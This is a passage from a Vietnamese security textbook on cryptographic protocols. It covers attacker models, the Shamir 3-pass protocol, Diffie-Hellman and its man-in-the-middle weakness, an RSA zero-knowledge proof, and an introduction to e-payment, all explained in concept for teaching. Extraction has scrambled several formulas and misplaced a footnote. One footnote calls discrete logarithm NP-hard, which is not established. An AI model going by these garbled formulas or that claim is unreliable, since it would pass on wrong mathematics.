Nếu như protocol được coi như là nghi thức giao tiếp để các bên làm việc với nhau thì đối với GTMM, bên dưới cái vỏ „ngoại giao‟ đó là các kỹ thuật, các thuật toán mật mã được vận dụng, cài đặt trong các bước cụ thể của protocol. Các tấn công của kẻ phá hoại, nhằm phá hoại tính an ninh của hệ thống cũng như xâm phạm tính bí mật riêng tư của thông tin, là có thể hướng vào một trong các yếu tố sau: các xử lý kỹ thuật, các thuật toán mật mã hay là chính bản thân protocol. Trong phần này chúng ta hãy gác lại khả năng thứ nhất - giả sử rằng các kỹ thuật và thuật toán mật mã đều được đảm bảo tốt, an toàn - và chúng ta chỉ xem xét khả năng thứ hai, tức là phân tích các dạng tấn công có thể, trong đó kẻ thù lợi dụng các kẽ hở logic của protocol để mà kiếm lợi hoặc phá hoại. Các dạng tấn công này có thể phân thành hai loại chính như sau.
Với dạng tấn công thụ động (passive attack), kẻ địch chỉ đứng ngoài nghe trộm chứ không gây can thiệp hay ảnh hưởng gì đến protocol. Mục đích của nó là cố gắng quan sát và thu lượm thông tin. Tuy nhiên thông tin nghe trộm được chỉ là thông tin đã được mã hóa, do đó kẻ địch cần phải biết cách phân tích giải mã thì mới dùng được6.
Mặc dù hình thức tấn công này không mạnh những rất khó phát hiện vì kẻ thù không gây động. Vì vậy người ta phải nghĩ cách ngăn chặn trước loại tấn công này. Như đã biết, kẻ nghe trộm ở đây được gọi đến thông qua tên Eve.
Với dạng tấn công chủ động (active attack), kẻ địch là một thế lực trong mạng nắm nhiều khả năng và phương tiện để có thể chủ động can thiệp và gây ảnh hưởng phức tạp. Nó có thể đóng giả, núp dưới một cái tên khác, can thiệp vào protocol bằng những thông báo kiểu mới, xóa bỏ những thông báo đang phát trên đường truyền, thay thế thông báo thật bằng thông báo giả, phát lại nhiều lần một thông báo thật đã được ghi lại trước đó với mục đích gây nhiễu, ngắt ngang chừng các kênh thông tin và sửa chữa vào các kho thông tin lưu trên mạng. Các khả năng khác nhau này là phụ thuộc vào tổ chức mạng máy tính và vai trò của kẻ địch trên mạng.
Kẻ tấn công trong tấn công thụ động chỉ cố gắng thu lượm thông tin từ các bên tham gia protocol, thông qua thu thập các thông báo truyền đi giữa các bên để mà phân tích giải mã. Trong khi đó kẻ tấn công chủ động có thể gây ra các tác hại rất đa dạng phức tạp. Kẻ tấn công có thể có mục đích thông thường đơn thuần là tóm được tin mà nó quan tâm, nhưng ngoài ra nó còn có thể gây ra các phá hoại khác như phá hoại đường truyền và làm sai lạc các thông báo qua lại, hạ thấp chất lượng hoạt động của hệ thống hay nghiêm trọng và phức tạp hơn là tìm cách đoạt quyền truy nhập vào những hệ thống thông tin mà chỉ dành cho những người có đủ thẩm quyền.
Kẻ địch trong tấn công chủ động quả thật là nguy hiểm, đặc biệt là trong các protocol mà các bên khác nhau không nhất thiết là phải tin nhau. Hơn nữa phải nhớ rằng kẻ địch không phải chỉ có thể là những kẻ xa lạ bên ngoài mà nó có thể là một cá
6 Tấn công trong trường hợp này, trong ngữ cảnh chung của Cryptography, thường được gọi là Ciphertext Only Attack


## Trang 209
<a id="p209"></a>

Cơ sở An toàn Thông tin – 2014
208 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội nhân hợp pháp trong hệ thống, thậm chí ngay chính là người quản trị hệ thống. Ngoài ra còn có thể có nhiều cá nhân liên kết với nhau thành một nhóm kẻ địch và sức mạnh của chúng sẽ tăng lên gây nguy hiểm rất nhiều. Như đã biết, ở đây ta đã quy ước gọi những kẻ tấn công chủ động rất nguy hiểm này qua cái tên Mallory.
Một điều cũng có thể xảy ra là Mallory lại là chính một đối tác trong protocol.
Anh ta có thể có hành động lừa dối hoặc là không chịu tuân theo protocol. Loại kẻ địch này được gọi là kẻ lừa đảo7 (cheater). Kẻ lừa đảo thuộc loại thụ động thì có thể làm đúng theo protocol nhưng lại cố tình thu nhặt thêm thông tin từ các bên đối tác hơn là được phép theo qui định. Kẻ lừa đảo chủ động thì phá vỡ protocol để lừa dối. Rất khó để giữ an toàn cho một protocol nếu như phần lớn các bên tham gia đều là những kẻ lừa đảo chủ động, tuy nhiên đôi khi ngưòi ta cũng có các biện pháp để các bên hợp pháp có thể dò ra được sự lừa đảo đang diễn ra. Tất nhiên, các protocol cũng cần phải được bảo vệ để chống lại những kẻ lừa đảo loại thụ động.
10.4 NHÌN LẠI MỘT SỐ GIAO THỨC MẬT MÃ ĐÃ HỌC
Giao thức Needham-Schroeder (về trao chuyển khóa sử dụng trung gian đáng tin cậy) là một giao thức mật mã điển hình mà ta đã khảo sát ở chương 5. Giao thức này nhằm giải quyết một bài toán cơ bản trong truyền tin bảo mật dùng mật mã khóa đối xứng; đó là làm sao để tạo được một bí mật (khóa đối xứng) chia sẻ giữa hai bên qua một mạng truyền thông công cộng. Không những giao thức này giúp thiết lập nên một kênh bảo mật dùng khóa đối xứng, mà nó còn xác lập cơ chế xác thực cần thiết giữa các bên liên quan, Alice có thể xác thực được sự có mặt của Cathy, Bob có thể xác thực được sự có mặt của Alice. Chính nhờ thế mà giao thức này có thể chống lại được tấn công phát lại (replay attack), một loại tấn công phổ biến nhất.
Trong phần trình bày đó (thuộc chương 5), chúng ta đã khảo sát một quá trình phát triển dần của giải pháp: nêu bài toán và làm rõ giả thiết, nêu một giải pháp đơn giản thô sơ, phân tích những điểm yếu, nêu giải pháp cải tiến, tiếp tục phân tích đánh giá và đưa tiếp các cải tiến chi tiết hơn … Phần trình bày đó, có thể nói, đã làm khá rõ việc xây dựng một giao thức mật mã tốt là phức tạp và tinh tế như thế nào. Song song với những ý tưởng xây dựng hoặc cải tiến, ta cần phải có còn mặt nhìn phân tích để đánh giá, tìm ra điểm yếu để có thể khắc phục và làm tốt hơn.
Phần xác thực nói trên trong Needham-Schroder cũng đã bước đầu chỉ ra cách dùng một kỹ thuật khá phổ biến trong xây dựng giao thức mật mã; đó là kỹ thuật thách thức-đáp ứng (challenge-response) sử dụng giá trị số ngẫu nhiên. Chính kỹ thuật này
7 Đến đây, Alice nhận được thùng hàng không suy suyển, chỉ việc khệ nệ bê về phòng riêng, che lỗ khóa lại, dùng chìa riêng của mình để mở tháo E2 và lấy ra vật quý của
Bob. Nhân viên bưu điện và bố mẹ Alice dù tò mò đến đâu cũng không thể làm phiền được hai bạn trẻ của chúng ta! Mặc dù cách làm này hơi tốn kém một tý thật nhưng thỏa mãn được ý muốn kỳ cục của đôi trẻ.


## Trang 210
<a id="p210"></a>

Cơ sở An toàn Thông tin – 2014
209 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội cũng đã được nêu ra như một giải pháp hữu hiệu nhất cho xác thực bằng mật khẩu, mà được nêu lên trong chương 6 tiếp theo. Kỹ thuật mật khẩu dùng một lần (one-time password) thông qua giao thức S/Key Lamport cũng thể hiện ý tưởng này.
Trong chương 5, chúng ta cũng đã thảo luận một số giải pháp tạo khóa đối xứng bí mật trên cơ sở sử dụng hệ thống khóa công khai (nếu có) và chỉ rõ điểm yếu có thể có: sử dụng tấn công kẻ ngồi giữa (the-man-in-the-middle) có thể khống chế và thao túng việc trao đổi khóa công khai. Chính vì thế khóa công khai cần phải được phát hành dưới dạng chứng chỉ bởi các cơ quan uy tín thích hợp, tức là đòi hỏi sử xuất hiện của một hạ tầng cơ chế vận hành (public key infrastructure).
10.5 MỘT SỐ GIAO THỨC CĂN BẢN VÀ NÂNG CAO
Trong phần này chúng ta sẽ tiếp tục khảo sát một số giao thức quan trọng khác, để qua đó có thể trang bị một số kiến thức cơ bản và kỹ thuật quan trọng trong việc làm quen và phân tích, đánh giá các giao thức mật mã, cũng như ứng dụng của chúng trong các lĩnh vực đời sống.
10.5.1 Trao đổi tin mật không cần trao đổi khóa (Shamir 3-pass protocol)
Ví dụ 10.5
Đây là một ví dụ đơn giản về
thiết kế một GTMM. Sau đây là
phát biểu của bài toán với một
hình thức của đời thường. Giả sử
Bob muốn gửi một bưu phẩm đặc
biệt qua bưu điện cho Alice,
người mà anh ta có quan hệ trên
mức bình thường. Tuy nhiên Bob
có lý do mà ngượng ngùng không
muốn để người khác đặc biệt là
cha của Alice nhìn thấy món quà
này. Hai người thống nhất qua
điện thoại sẽ bỏ bưu phẩm vào
thùng và khóa lại nhưng nảy sinh
vấn đề tất nhiên là Bob không thể
gửi chìa khóa đi kèm với gói
hàng.
Hình 10.1 Giao thức Shamir truyền tin mật không khóa


![is-textbook trang 210](../assets/is-textbook/p0210.webp)


## Trang 211
<a id="p211"></a>

Cơ sở An toàn Thông tin – 2014
210 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Shamir đưa cách giải quyết 3 bước như sau:
1. Bob bỏ bưu phẩm vào thùng và khóa bằng khóa E1, rồi gửi cả đi.
2. Alice nhận được thùng hàng bèn lấy khóa riêng E2 của cô ta mà khóa thêm vào rồi gửi trả lại Bob.
3. Bob nhận lại được thùng hàng, mở tháo khóa E1 rồi lại gửi lại cho Alice.
Sơ đồ trên có thể được áp dụng để chuyển tin bí mật giữa hai bên A và B dù hai bên không có sẵn khóa bí mật dùng chung thống nhất từ trước. Ta hãy giả sử A sẽ dùng hệ mật mã với khóa Z1, B dùng hệ mật mã với khóa Z2. Protocol như sau:
1. A cần gửi tin X cho B. A mã hóa Y1
= EZ1
(X), rồi gửi Y1
cho B
2. B mã hoá Y2
= EZ2
(Y1
) rồi gửi cho Y2
cho A.
3. A giải mã Y3
= E-1
Z1
(Y2
) rồi gửi cho Y3
cho B.
Bây giờ B thu được Y3
và chỉ việc giải mã để thu được X = E-1
Z2
(Y3)
Điều kiện để cho protocol trên hoạt động đúng (giống như mô tả qua ví dụ đời thường ở trên) là ta phải chọn các hệ mã hoá E1 và E2 sao cho thoả mãn tính giao hoán:
EZ2
(EZ1
(X) = EZ1
(EZ2
(X) (*)
Thật vậy, với điều kiện này ta có thể biến đổi như sau:
X = E-1
Z2
(Y3) = E-1
Z2
(E-1
Z1
(Y2
)) = E-1
Z2
(E-1
Z1
(EZ2
(Y1
))
= E-1
Z2
(E-1
Z1
(EZ2
(EZ1
(X))) = E-1
Z2
(E-1
Z1
(EZ1
(EZ2
(X)))
= E-1
Z2
(EZ2
(X) = X
do đó B có thể tính X qua X = E-1
Z2
(Y3)
Như vậy để xây dựng thành công protocol ta phải đi tìm một thuật toán mã hóa thích hợp mà thỏa mãn được (*). Điều này không phải là tầm thường vì có những phép mã hóa thỏa mãn được (*) nhưng lại gây nên những rắc rối khác như ví dụ sau đây:
Ví dụ 10.6. Lấy E1 và E2 là các biến đổi mã one-time-pad 8, ta có
Y1
= X ⊕ Z1
Y2
= Y1
⊕ Z2
= X ⊕ Z1
⊕ Z2
Y3
= Y2
⊕ Z1
= X ⊕ Z2
Do đó ta có X= Y3
⊕ Z2
. Tuy nhiên vấn đề là thuật toán mã hóa này không thể dùng được vì nó đồng thời lại kéo theo tính chất sau đây:
Y1
⊕ Y2
⊕ Y3
= X!
8 Nhắc lại One-time pad là hệ mã bí mật tuyệt đối duy nhất trong đó khoá được chọn là một chuỗi bít ngẫn nhiên có độ dài đúng bàng tin gửi, còn mã được tạo bằng cách đem
XOR hai chuỗi bit tin gửi và khoá với nhau; giải mã bằng cách lấy bản mã XOR với bản khoá. Nên nhớ hệ này có tính thực tế rất hạn chế vì khoá dài như tin cần gửi và chỉ được dùng một lần.


## Trang 212
<a id="p212"></a>

Cơ sở An toàn Thông tin – 2014
211 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Nghĩa là Eve ngồi giữa nghe trộm được các thông báo Y1
, Y2
, Y3
và chỉ việc đem XOR
chúng lại là thu được tin gốc X.
Tuy nhiên lựa chọn hàm mật mã như ví dụ sau đây thì sẽ thành công.
Ví dụ 10.6. Sử dụng phép lấy lũy thừa trong trường Zp
. Giả sử X là một phần tử khác
không của Zp
, với p công khai. Mỗi NSD chọn ngẫu nhiên một số e sao cho 1<e<p và
(e, p-1) =1.Sau đó sử dụng giải thuật GCD mở rộng để tính d= e-1 (mod p-1). Các số e và d được giữ bí mật. Sau đây là một ví dụ minh họa bằng số cụ thể.
Chọn p=17. Alice chọn eA
= 3 và tính dA
=11 (mod 16). Bob chọn eB
=5 và tính
dB
= 13.
Để gửi một thông báo mật m=2 cho Bob,
1. Alice → Bob: Y1
= 23 = 8 (mod 17)
2. Bob → Alice: Y2 = 85 = 9 (mod 17)
3. Alice → Bob: Y3
= Y2
11 = 911 = 15 (mod 17)
4. Cuối cùng Bob tính và thu được thông báo m như sau:
m = Y3
dB = 1513 = 2 (mod 17)
Tất nhiên, đây vẫn là một protocol đơn giản, nhưng qua đây bạn có thể có một hình dung về công việc thiết kế một GTMM. Bên ngoài trông có vẻ đơn giản tuy nhiên công việc này đòi hỏi hiểu biết nhiều, nhất là về các công cụ toán học. Chúng ta cũng chưa đề cập gì đến việc chứng minh một protocol là đúng đắn. Ở đây ta nói đến phép chứng minh hình thức, tức là khả năng dùng công cụ logic hình thức và các hệ tiên đề để chứng minh một protocol là đúng, hơn là dựa vào phân tích trực giác. Yêu cầu chứng minh hình thức với mỗi giao thức thường là vấn đề nan giải nhất (nhiều khi không làm được đối với các giao thức phức tạp) trong việc phân tích đánh giá mỗi giao thức.
10.5.2 Giao thức thống nhất khoá Diffie-Hellman
Đây là một giao thức rất quan trọng, được sử dụng phổ biến trong hầu hết các gói giải pháp bảo mật phổ biến trên Internet (TLS, IPSEC). Mục đích của giao thức này là nhằm tạo ra một khóa chung giữa 2 bên A và B thông qua mạng công cộng mà không sử dụng người thứ ba (hãy so sánh với Needham-Schroeder giới thiệu ở chương
5). Giao thức này được xây dựng như một hệ khóa công khai dù không phải là một hệ mật mã công khai. Nó được đề xuất trong bài báo nổi tiếng của Diffie và Hellman cùng với ý tưởng về xây dựng hệ thống khóa côn khai (“New direction in Cryptography”,
1976). Tuy nhiên một nhà bác học làm trong cơ quan tình báo Anh (Williamson) sau đó cũng đã lên tiếng nói rằng ông đã nghĩ ra giao thức này từ trước nhưng không thể công bố mà phải giữ bí mật trong nội bộ. Phần trình bày sau đây sẽ nêu ngắn gọn tư tưởng của giải pháp và ví dụ minh họa số cho thuật toán.


## Trang 213
<a id="p213"></a>

Cơ sở An toàn Thông tin – 2014
212 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Để thiết lập hệ thống, A và B thống nhất chọn một số nguyên tố p, một phần tử nguyên thuỷ (primitive element) 1<α<p, tức là:
{α0, α1, α2, ..., αp-1} = {1,2,3 ..., p-1}
Trong một hệ thống nhiều người sử dụng, các giá trị α và p có thể coi là tham số hệ thống mà tất cả mọi người đều biết. Đối với bất kỳ số nguyên tố nào cũng có nhiều phần tử nguyên thủy, hay còn gọi là phần tử sinh ra Zp
, và nhiều phần từ khác (thuộc
vào Zp
) mà không phải là nguyên thủy. Tuy nhiên ta không khảo sát tính chất toán học này ở đây. Hai bên A và B sau đó sẽ lựa chọn các khóa bí mật (XA
, XB
) cho mình và
thiết lập các giá trị có thể gọi là khóa công khai tương ứng (YA
, YB
).
4. A chọn một số ngẫu nhiên XA
, 1≤ XA
≤p. B chọn một số ngẫu nhiên XB
, 1≤ XB
≤p.
5. A →B: YA
= αXA±p
6. B → A: YB
= αXB±p
7. Cuối cùng A tính:
p
p
Y
K B
A
A
B
A
X
X
X
X
X
B
±
=
=
±
= α
α )
(
)
(
B tính:
p
p
Y
K B
A
B
A
B
X
X
X
X
X
A
±
=
=
±
= α
α )
(
)
(
Như vậy ta thấy hai bên A và B đã trao đổi hai giá trị luỹ thừa của α, (với bậc XA và
XB
) và từ đó hai bên đều cùng tính được cùng một số K cũng là luỹ thừa của α với bậc bằng tích XA
XB
. Vì XA
và XB
là được giữ bí mật và không truyền đi nên K cũng là bí mật, tức là hai bên có thể thống nhất chọn số K chung này làm khoá bí mật chung.
Kẻ thù chỉ có thể nghe trộm được YA
,YB
truyền qua mạng, để tính được K nó
cần phải biết XA
,XB
. Dựa vào YA
tìm XA
là khó: Độ an toàn của hệ thống quyết định bởi tính khó của bài toán tính logarit rời rạc. Sau đây là một ví dụ minh hoạ cụ thể cho giao thức trao chuyển khoá Diffie-Hellman
Tuy nhiên giao thức này vẫn có điểm yếu: nó là không an toàn đối với tấn công kẻ ngồi giữa thao túng (the man-in-the-middle attack). Trong phép tấn công này, kẻ thù
C là rất mạnh và hiểm: C lẻn vào ngồi vào vị trí giữa A và B (vì tất nhiên A và B cách mặt nhau trên mạng) và đóng giả mỗi bên khi liên lạc với phía bên kia (đóng giả làm A để giao tiếp với B, và đóng giả là B để giao tiếp với A) và qua đó thiết lập khoá chung giữa A và C, B và C. Trong khi đó A và B cứ tưởng là mình đang thiết lập khoá chung giữa A và B với nhau. Kết cục A và B hoá ra nói chuyện với C chứ không phải là nói chuyện với nhau.
10.5.3 Zero-knowledge protocols
Nếu bạn nhập cảnh vào một đất nước thì người ta sẽ yêu cầu bạn trình hộ chiếu và Visa, nếu bạn muốn vào một tòa nhà có bảo vệ thì bạn cần phải cho xem chứng


## Trang 214
<a id="p214"></a>

Cơ sở An toàn Thông tin – 2014
213 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội minh thư, nếu bạn muốn đi qua một phòng tuyến thì bạn phải cho biết một mật khẩu.
Như vậy để bạn có thể chứng thực được mình chính là mình và mình có đủ thẩm quyền được phép làm gì đó thì bạn phải trình cho người gác xem một vật sở hữu gắn liền với bạn. Đó là thế giới thực truyền thống. Nhưng trong thế giới mạng với sự trang bị của
LTMM bạn lại có thể có những phép màu là thông qua những protocol đặc biệt mà ở đó ta không cần cho xem vật sở hữu của ta (coi nó như một bí mật) mà vẫn chứng minh được cho người thẩm tra/người gác Victor rằng đúng là thật sự ta đang sở hữu vật đó.
(Có phải bạn thấy nó như một điều phi lý không?!). Trường hợp này có thể rất cần thiết9. Điều này có thể thực hiện được thông qua khả năng của Peggy trả lời được một số câu hỏi của Victor - tuy nhiên không vì thế mà các câu trả lời lại lộ ra một chút thông tin cho phép Victor có thể đoán được vật sở hữu bí mật đó. Mật vẫn hoàn mật, dù Victor-gián điệp có ranh ma đến đâu cũng chỉ thu được số 0 về thông tin riêng tư của Peggy. Chính vì thế những protocol này được gọi với cái tên là zero-knowledge protocol; chúng cho phép các thao tác quan trọng như chứng minh danh tính
(identification) hay trao chuyển khóa (key exchange) có thể cài đặt được mà không làm lộ một chút bí mật nào. Những tính chất này đặc biệt hấp dẫn khi áp dụng trong smart card.
Trước khi nêu một protocol làm ví dụ minh họa, ta nhắc lại các bên tham gia và có thể có can thiệp vào:
- Peggy người chứng minh (the prover): Peggy nắm được một thông tin và muốn chứng minh cho Victor hay nhưng không muốn tiết lộ thông tin đó.
- Victor người thẩm tra (the verifier): Victor được quyền hỏi Peggy một loạt câu hỏi cho đến khi nào anh ta chắc chắn là Peggy nắm được thông tin mật đó. Victor không thể suy tìm được thông tin này ngay cả khi anh ta có cố tình lừa đảo hoặc không tuân thủ protocol.
- Eve người nghe trộm (Eavesdropper): Eve nghe trộm cuộc đối thoại trên mạng.
Protocol cần phải chống lại không để Eve lấy được tin đồng thời đề phòng replay attack, tức là khả năng Eve sao chép các thông báo của Peggy phát đi và dùng lại sau này để lừa Victor.
- Mallory kẻ địch tiềm năng nguy hiểm nhất (the malicious active attacker): Loại này vừa nghe trộm lại vừa có khả năng can thiệp bằng cách xóa, thay thế hay sửa đổi các thông báo của Peggy và Victor trên mạng.
Bí mật cần chứng minh là một mẩu thông tin như là một mật khẩu, một khóa riêng bí mật của một hệ khóa công khai hay là một đáp số của một vấn đề toán học học búa. Sau đây là một ví dụ về giao thức như vậy, trong đó một người cần chứng minh sự
9 Người gác chỉ có nghĩa vụ kiểm tra xem ta có thẩm quyền để ra vào một địa điểm nào đó hay không nhưng chính người gác chưa chắc có quyền đó. Nếu bạn là một VIP, còn người gác lại làm tay sai cho một tổ chức nào khác thì các thông tin riêng tư của bạn có thể bị thu thập gây bất lợi cho bạn.


## Trang 215
<a id="p215"></a>

Cơ sở An toàn Thông tin – 2014
214 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội sở hữu của mình về một tin mật đã được mã hóa bằng hệ RSA (proof of a plaintext possession).
Giao thức PPP chứng minh sở hữu một tin mật trong RSA
Giả sử (n,e) là một hệ khóa công khai RSA của một tổ chức nào đó. Giả sử
Peggie được sở hữu và muốn chứng minh rằng cô ta biết một bản tin (plaintext) m là đã bị mã hóa thành bản mã (ciphertext) c trong hệ RSA này, tức là c= me (mod n). Cô ta muốn chứng minh sự sở hữu này với Viktor mà không thể để lộ nó (chẳng hạn như trong một vụ bán thông tin bí mật), thì một giao thức như sau có thể tiến hành:
1. P → V: y=re với r ←R Zn
2. V → P: b ←R{0,1}.
3. P → V: z = r*mb (tức là z=r nếu b=0 hoặc z=rm nếu b=1)
4. V kiểm tra kết quả như sau: nếu anh ta đã gửi b=0 ở bước 2 thì anh ta kiểm tra xem có thực ze=y, nếu anh ta đã gửi đi b=1 ở bước hai thì anh ta kiểm tra xem ze=y*c có đúng không.
Ký hiệu ←R S có nghĩa là chọn (sinh) 1 giá trị ngẫu nhiên từ tập S cho trước (khả năng lựa chọn mọi phần tử của S là như nhau).
Bốn bước này có thể lặp đi lặp lại rất nhiều lần và Victor có thể thay đổi giữa gửi b=0 và b=1 ở bước thứ hai một cách ngẫu nhiên tùy ý để thật yên tâm rằng thực sự
Peggie là chủ nhân của thông tin m.
Bạn đọc hãy tự lý giải cho mình những nhận xét sau đây:
1. Peggie thực sự (tức là không phải mạo danh), người biết m, thì luôn luôn đáp ứng thành công. Tính chất này được gọi tính đầy đủ của một ZKP (completeness)
2. Nếu Mallory mạo danh Peggie thì anh ta sẽ thất bại với xác xuất rất cao (tùy thuộc vào số lần mà Victor lặp lại 4 bước của protocol). Tính chất này được gọi tính vững chãi (soundness).
3. Dù làm thế nào (tăng số lần lặp đi lặp lại và thay đổi giá trị b) Victor cũng không thể biết được gì hơn về m ngoại trừ điều rằng nó là một giá trị mà nếu đem lũy thừa số mũ e thì thu được giá trị c 10.
10.6 ỨNG DỤNG: GIỚI THIỆU VỀ THANH TOÁN ĐIỆN TỬ
Trong những năm gần đây, với sự phát triển mạnh mẽ của công nghệ thông tin và đặc biệt là sự phát triển của mạng Internet với tính xã hội hóa cao, việc ứng dụng
Công nghệ thông tin không chỉ còn ở mức áp dụng vào các ngành công nghiệp hay các công cụ hỗ trợ quản lý mà đã dần đi vào cuộc sống của mỗi cá nhân trong xã hội. Với
10 Cần lưu ý rằng bài toán tìm DLP (Discrete Logarithm Problem) được coi là bài toán NP-khó và không có lời giải thời gian đa thức (tức là với những con số chọn đủ lớn thì thực tế không thể thực hiện được dù giả sử có trong tay các siêu máy tính thì thời gian thực hiện cũng mất hàng nghìn năm!)


## Trang 216
<a id="p216"></a>

Cơ sở An toàn Thông tin – 2014
215 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội khả năng kết nối giữa các máy tính trên toàn thế giới, Internet đã trở thành một môi trường thông tin liên lạc, truyền tải thông tin hết sức năng động, đa dạng và linh hoạt.
Sự phát triển của Internet thể hiện rõ ở việc các trang web cung cấp thông tin về các doanh nghiệp và dịch vụ đã trở nên hết sức phổ biến. Người ta thấy ở đó ngoài chức năng cung cấp các thông tin về kinh tế, thể thao hay các thông tin về công nghệ, trang
Web còn là một công cụ rất tốt để quảng cáo, một địa điểm trưng bày hàng mà mọi người đều có thể "tới thăm" một cách dễ dàng. Và tiếp theo đó là dễ dàng "đặt mua", tuy nhiên khâu giao hàng và chuyển tiền lại là một công việc phức tạp hơn nhiều.
Trong các hệ thống mua bán trên Internet hiện nay, hàng hóa được chia làm hai loại: những hàng hóa có hình thái vật lý cụ thể, chẳng hạn như sách, máy tính, đĩa CD, và những loại hàng hoá có hình thái phi vật chất, đó là các thông tin số hoá chẳng hạn như ca nhạc, hình ảnh, dịch vụ đánh bạc, các chương trình trò chơi ... Với những mặt hàng vào loại thứ nhất, việc giao hàng sau khi nhận được đơn đặt hàng là chuyển tới cho các hãng vận chuyển để tới tay người mua và sau đó, chứng từ giao hàng lại được hãng vận chuyển chuyển lại cho người bán. Còn với loại hàng hóa thứ hai thì đơn giản hơn nhiều: tất cả việc giao hàng chỉ đơn giản là truyền file trên mạng Internet với cơ chế truyền tin bảo mật.
Còn ở khâu thanh toán qua mạng: vấn đề không còn đơn giản như vậy. Hiện tại, hầu hết các dịch vụ mua bán hàng hóa trên mạng đều sử dụng hình thức thanh toán bằng thẻ tín dụng (credit card) để thanh toán. Người sử dụng cần nhập vào các thông tin: tên người sử dụng, mã số thẻ, ngày hết hạn của thẻ. Nhưng vì thẻ tín dụng là một công cụ sử dụng phổ biến cho các thanh toán khác nhau nên những thông tin trên sẽ có rất nhiều người biết. Và do đó, tình hình sẽ xảy ra là “nếu tôi biết những thông tin thẻ tín dụng của anh thì hoàn toàn tôi có thể mua một món hàng trên mạng (an toàn hơn là loại thứ hai) còn anh là người trả tiền” - gian lận kiểu này không thể hạn chế được.
Thực tế hiện nay, các gian lận về thẻ trên Internet chiếm từ 6-7% tổng số các giao dịch thẻ ở các nước châu Âu, và tỷ lệ này ở châu Á là 10%. Tại Việt Nam, tuy dịch vụ thẻ tín dụng được đưa vào áp dụng vào cuối năm 1996 nhưng đến nay, tỷ lệ các giao dịch gian lận trên tổng số các giao dịch là hơn 10%, cứ trong 5 giao dịch gian lận thì có 4 giao dịch gian lận mua hàng trên Internet và trong 4 giao dịch đó thì có 1 giao dịch là mua hàng hoá, 3 giao dịch là sử dụng các dịch vụ khác.
Như vậy rõ ràng có thể kết luận rằng, trên thế giới hiện nay, nhu cầu về thương mại điện tử rất phổ biến nhưng các vấn đề hạ tầng xoay quanh thanh toán điện tử vẫn chưa được giải quyết tương xứng và đáp ứng được các đòi hỏi đặt ra. Do đó có thể kết luận việc nghiên cứu xây dựng các hệ thống thanh toán điện tử để đảm bảo an toàn thông tin trong các dich vụ thương mại điện tử là một hướng nghiên cứu rất cần thiết hiện nay.
Việc xây dựng các hệ thống thanh toán điện tử về mặt kỹ thuật chính là ứng dụng các thành tựu của lý thuyết mật mã (cryptology). Các mô hình thanh toán được trừu tượng hoá bằng các mô hình hệ thống phân tán với các giao thức mật mã được xây dựng để đảm bảo an toàn cho việc giao dịch thông tin giữa các bên tham gia. Thực tế


## Trang 217
<a id="p217"></a>

Cơ sở An toàn Thông tin – 2014
216 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội cho thấy, để đảm bảo đồng thời rất nhiều đòi hỏi phức tạp khác nhau, các giao thức mật mã trong thanh toán điện tử, đặc biệt trong các hệ thống mô phỏng tiền mặt điện tử
(electronic cash) là các giao thức có độ phức tạp rất cao, đòi hỏi những kỹ năng đặc biệt trong nghiên cứu đáng giá. Tuy nhiên những năm gần đây tính chất khó khăn nay đem lại hứng thú cao và tạo nên một sức thu hút nghiên cứu lớn, đem lại rất nhiều kết quả khoa học. Chính sức hút này đã đem lại những cố gắng để nghiên cứu phát triển các hệ mật mã cơ bản để từ đó áp dụng vào xây dựng các giao thức thanh toán. Vì thế có thể nói nghiên cứu thanh toán điện tử đã có một tác động quay trở lại rất tốt đối với các mạch nghiên cứu lý thuyết cơ bản trong ngành mật mã.
10.6.1 Tổng quan về thanh toán điện tử
Về mục đích, thanh toán điện tử là hệ thống cho phép các bên tham gia tiến hành mua bán được, tương tự như các phương thức thanh toán đã có. Tuy nhiên về cách giao dịch thì hoàn toàn mới, người sử dụng tiến hành xử lý thanh toán bằng các phương pháp mới thông qua các khâu được thực hiện hoàn toàn trên máy tính. Tóm lại, mặc dù bản chất của các mô hình thanh toán điện tử cũng là mô phỏng lại những mô hình mua bán truyền thống, nhưng từ các thủ tục giao dịch, thao tác xử lý dữ liệu rồi thực hiện chuyển tiền, tất cả đều thực hiện thông qua máy tính được nối mạng bằng các giao thức riêng chuyên dụng.
Trước hết về mặt mô hình, một phương thức thanh toán nói chung là một mô tả hoạt động của một hệ thống (trong thanh toán điện tử, đó là một hệ thống xử lý phân tán) có nhiều bên tham gia, trong đó có hai bên cơ bản là bên mua (người trả tiền) và bên bán (người được trả tiền). Trong thanh toán điện tử các bên được đại diện bởi các máy tính của mình nối với nhau qua mạng máy tính, sử dụng chúng để thực hiện các giao thức thanh toán (payment protocol).
Hệ thống còn có thể có sự tham gia của các tổ chức tài chính như là các ngân hàng đại diện của mỗi bên. Trong một số hệ thống thanh toán lại sử dụng một thực thể khác đóng vai trò là nhà môi giới, đảm nhiệm việc phát hành những hình thức của tiền
(một vật thể nào đó mang giá trị trao đổi thanh toán) thường được gọi là đồng tiền số
(digital coin), tiền điện tử (electronic cash) hoặc séc điện tử (electronic cheque) và đổi lại thành tiền thật cho các bên tham gia.
Đặc trưng của mô hình đang xét là các bên giao dịch với nhau để chuyển tiền, thay vì tiền mặt, các bên trong thanh toán điện tử sẽ trao đổi với nhau các chứng từ được số hoá (thành những chuỗi bits là hình thức duy nhất máy tính có thể dùng được).
Bản chất là bên được thanh toán có thể thông qua nhà băng của mình (và tất nhiên là phải liên hệ đến nhà băng của bên thanh toán) để chuyển tiền vào tài khoản của mình.
Các quá trình này sẽ được phản ánh trong các giao thức thanh toán trong mỗi hệ thống, tức là tập hợp thứ tự các bước truyền gửi thông tin và xử lý số liệu giữa các bên để đạt được mục đích là chuyển đầy đủ các thông tin chứng từ thanh toán và đảm bảo an toàn công bằng cho mỗi bên theo yêu cầu tường minh ban đầu.


## Trang 218
<a id="p218"></a>

Cơ sở An toàn Thông tin – 2014
217 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
